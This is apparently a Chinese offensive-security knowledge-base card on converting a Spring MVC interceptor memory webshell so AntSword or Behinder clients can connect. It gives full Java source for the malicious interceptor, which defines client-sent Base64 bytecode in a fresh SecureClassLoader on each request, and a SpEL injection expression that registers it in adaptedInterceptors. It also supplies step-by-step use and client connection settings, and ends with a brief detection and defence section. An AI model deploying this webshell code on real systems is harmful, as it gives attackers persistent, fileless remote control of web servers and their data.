---
id: web-java-framework-spring-interceptor-memshell-antsword-fresh-classloader
title: Spring 拦截器内存马改造为蚁剑/冰蝎可连：preHandle 每请求新建 SecureClassLoader 反射 defineClass 并调用 equals
type: scenario
domain: web
path: web/java/framework/spring
technique: spring-interceptor-memshell-antsword-dynamic-classloader
tags:
- web
- java
- spring
- memshell
- interceptor
- antsword
- behinder
- classloader
- defineclass
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V901
  verified_at: '2026-11-17T11:48:40+08:00'
  notes: 已对照原文与图1-16核对：拦截器实现/注册、运行时反射 adaptedInterceptors 注册、SpEL 注入表达式（defineClass 4参 + requestMappingHandlerMapping bean + add newInstance）、蚁剑 JSP 马结构、内部类产生 Madao$AUXILIARY.class 弃用、ClassLoader 抽象选 SecureClassLoader、最终 preHandle 用 SecureClassLoader.getDeclaredConstructor().newInstance() + ClassLoader.defineClass(byte[],int,int) + newInstance().equals(new Object[]{request,response})、蚁剑 URL /css/fac 密码 1234 GBK（图14-16）均吻合。修正触发路径表述：原文实测不存在的 /kkkkk?calc=111 也触发（404 但 calc 弹出，图4/9），原卡“请求路径必须是已存在路由”不成立，已改为路径任意。与 spring-mvc-interceptor-memshell 基础卡为同基础不同改造变体（related），保留并列。未实测。
url: /docs/web/java/framework/spring/web-java-framework-spring-interceptor-memshell-antsword-fresh-classloader/
draft: false
kb_aliases:
- Spring 拦截器内存马蚁剑连接
- 拦截器内存马适配蚁剑
- 内存马 defineClass 加载蚁剑 payload
- SecureClassLoader 每次新建
- 拦截器版冰蝎内存马
- adaptedInterceptors 内存马
---

## 一句话结论

把 Spring MVC 拦截器内存马从「固定命令执行」改造成蚁剑/冰蝎可连的通用 WebShell：恶意 `preHandle` 从请求参数取出客户端下发的 Base64 类字节码，反射调用 `ClassLoader.defineClass(byte[],int,int)` 加载，且**每次请求都新建一个 `SecureClassLoader` 实例**避免同名类重复定义异常，最后 `newInstance().equals(new Object[]{request, response})` 执行客户端类中的恶意方法；配合 SpEL 注入把该拦截器注册进 `adaptedInterceptors`，实现无文件落地、请求级远程控制。

## 原理

- **拦截器内存马基础**：Spring MVC 的 `AbstractHandlerMapping.adaptedInterceptors` 是运行期生效的拦截器列表，反射 `add` 一个恶意 `HandlerInterceptor` 后，之后每个请求都会先走其 `preHandle`。注册链与命令执行版见 [[web-java-framework-spring-mvc-interceptor-memshell]]。
- **蚁剑/冰蝎 JSP 马的加载模式**：客户端把恶意类（重写 `equals`）的 class 字节码 Base64 后放在请求参数（如 `1234`）里；服务端用自定义 `ClassLoader` 的 `defineClass` 定义类、`newInstance()` 实例化，再以 `equals(new Object[]{request,response})` 调用恶意逻辑。普通 JSP 马通过 `class AUXILIARY extends ClassLoader` 实现这一步。
- **改造难点一（单继承）**：恶意拦截器已经 `extends HandlerInterceptorAdapter`，无法再继承 `ClassLoader`。在拦截器内声明继承 `ClassLoader` 的内部类会产生 `Madao$AUXILIARY.class` 与 `Madao.class` 两个文件，单文件投放不便，因此放弃；改为**反射**调用 `ClassLoader.defineClass(byte[], int, int)`。
- **改造难点二（重复定义）**：同一个 `ClassLoader` 对同名类只能 `defineClass` 一次，重复会抛 `attempted duplicate class definition for name`，蚁剑反复下发同类名 payload 时必然触发。解法是每个请求都重新拿一个 **新的 ClassLoader 实例**：`ClassLoader` 是抽象类不能直接实例化，选其内置子类 `SecureClassLoader`，反射无参构造 `newInstance()` 后作为本次的 defineClass 载体，同名类每次都在新 loader 中定义，互不冲突。
- **SpEL 投递**：若入口是 SpEL 求值（如 `parser.parseExpression(input, new TemplateParserContext())`），可用 `T(...)` 语法在表达式内依次完成：反射 `defineClass` 定义恶意拦截器类、从 `DispatcherServlet.CONTEXT` 取 `WebApplicationContext`、`getBean("requestMappingHandlerMapping")`、反射 `adaptedInterceptors` 并 `add(newInstance())`。表达式用 `==`/`or` 串联多条语句并利用布尔短路保证执行顺序。
- **为什么等价于 WebShell**：拦截器本身只做「加载并调用客户端类的 equals」，具体功能（文件管理、命令执行、数据库操作）全部由客户端动态下发，蚁剑/冰蝎的连接协议原样可用；代码不落盘，仅在 JVM 内存中存在，重启即失效。

## 触发条件

- 目标为 Spring MVC 应用，攻击者已具备 SpEL 注入、JSP 执行或其他任意 Java 代码执行入口。
- 能取得 `WebApplicationContext` 与 `requestMappingHandlerMapping` Bean，且 `adaptedInterceptors` 可反射修改。
- JDK 允许反射访问 `ClassLoader.defineClass`（原文在 Java 1.8.0_221 / Spring Boot 2.5.1 实测；高版本 JDK 的模块化与反射限制需另找 defineClass sink，如 `ReflectUtils`、`Unsafe`）。
- 客户端（蚁剑/冰蝎）与目标 JDK 的 class 字节码版本匹配；原文实测不存在的路径 `/kkkkk?calc=111` 同样触发拦截器（响应 404 但命令执行），蚁剑 URL 也标注「路径任意」，实际以请求能进入对应 HandlerMapping 为准。

## 利用步骤

1. 编写恶意拦截器类：继承 `HandlerInterceptorAdapter`，`preHandle` 中读取参数 `1234`，Base64 解码后反射 `defineClass`，每次都 `new` 一个 `SecureClassLoader` 实例作为加载器，`newInstance().equals(new Object[]{request,response})`，命中时 `return false`。
2. 编译为 class 文件并 Base64 编码（注意不要使用内部类，否则产生多个 class 文件）。
3. 通过 SpEL 注入（或其它代码执行入口）定义并实例化该拦截器类，反射获取 `adaptedInterceptors` 后 `add`。
4. 首次请求完成注入；此后请求即经过该拦截器——原文实测不存在的 `/kkkkk?calc=111` 也会触发（响应 404 但 calc 弹出），并非必须命中现有路由。
5. 蚁剑添加 Shell：类型 JSP、URL 填任意可达路径（原文 `/css/fac`）、连接密码填 `1234`，连接后可浏览文件、执行命令；冰蝎同理。

## PoC

恶意拦截器类（核心逻辑）：

```java
package com.example.spel.controller;

import org.springframework.util.Base64Utils;
import org.springframework.web.servlet.handler.HandlerInterceptorAdapter;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.security.SecureClassLoader;

public class Madao extends HandlerInterceptorAdapter {
    public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler) throws Exception {
        String cls = request.getParameter("1234");
        if (cls != null) {
            byte[] value = Base64Utils.decodeFromString(cls);

            // 反射获取 defineClass(byte[], int, int)
            Method dm = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
            dm.setAccessible(true);

            // 每次新建 SecureClassLoader，规避 attempted duplicate class definition
            Constructor c = SecureClassLoader.class.getDeclaredConstructor();
            c.setAccessible(true);
            ClassLoader classLoader = (ClassLoader) c.newInstance();

            Class clazz = (Class) dm.invoke(classLoader, value, 0, value.length);
            clazz.newInstance().equals(new Object[]{request, response});
            return false;
        }
        return true;
    }
}
```

SpEL 注册表达式骨架（原文为一行、需 URL 编码）：

```text
#{((#M=T(ClassLoader).getDeclaredMethod("defineClass",T(String),T(byte[]),T(int),T(int)))==(#M.setAccessible(true)))
 or ((#M).invoke(T(Thread).currentThread().getClass().getClassLoader(),"com.example.spel.controller.Madao",
    T(org.springframework.util.Base64Utils).decodeFromString("<Madao.class 的 Base64>"),0,<字节长度>)
 ==(#F=T(org.springframework.web.servlet.handler.AbstractHandlerMapping).getDeclaredField("adaptedInterceptors")))
 or ((#F.setAccessible(true))==(#F.get(T(org.springframework.web.context.request.RequestContextHolder)
    .currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT",0)
    .getBean("requestMappingHandlerMapping")).add(T(Thread).currentThread().getClass().getClassLoader()
    .loadClass("com.example.spel.controller.Madao").newInstance())))}
```

蚁剑连接配置：URL 任意已存在路径（如 `/css/fac`）、连接密码 `1234`、类型 JSP、编码 GBK。

## 变体与关联

- 基础注册链与命令执行版见 [[web-java-framework-spring-mvc-interceptor-memshell]]；SpEL `defineClass` 投递方式另见 [[web-java-framework-spring-mvc-dynamic-controller-memshell]]。
- 同类内存马与类加载细节：JSP 自定义 ClassLoader 注册内存 Servlet 见 [[web-java-classloader-jsp-memory-servlet-webshell]]；冰蝎式字节码载荷组装见 [[web-java-classloader-behinder-bytecode-payload-assembly]]。
- 变体：Filter/Listener/Controller 形态的内存马都可套用「每请求新建 ClassLoader + defineClass + equals」模式适配蚁剑/冰蝎；高版本 JDK 可换 `ReflectUtils.defineClass`、`Unsafe.defineClass` 等 sink；也可改成固定回显命令而不用客户端类。
- 注意：内部类会产生多个 class 文件导致投放不便；同一 ClassLoader 重复定义同名类会抛 duplicate class definition 异常，必须每次新建加载器。

## 检测与防御

- 运行期检测：`adaptedInterceptors` 中出现非业务包、匿名类或类名异常的拦截器；请求参数中出现大段 Base64 且长度接近 class 文件（可看 `1234` 等短参数名携带 1KB 级数据）；`preHandle` 栈中出现 `ClassLoader.defineClass`。
- JVM 监控：频繁创建 `SecureClassLoader`/自定义 ClassLoader 实例、运行期 defineClass 调用、类名与业务无关的类加载；RASP 可挂 `ClassLoader#defineClass` 与 `HandlerMapping#getHandler` 组合检测。
- 防御：封堵 SpEL/JSP 等任意代码执行入口，减少可达的反射面；升级 JDK 并收紧模块反射；对 Spring 上下文与 HandlerMapping 关键字段做完整性监控；重启应用可清除内存马。
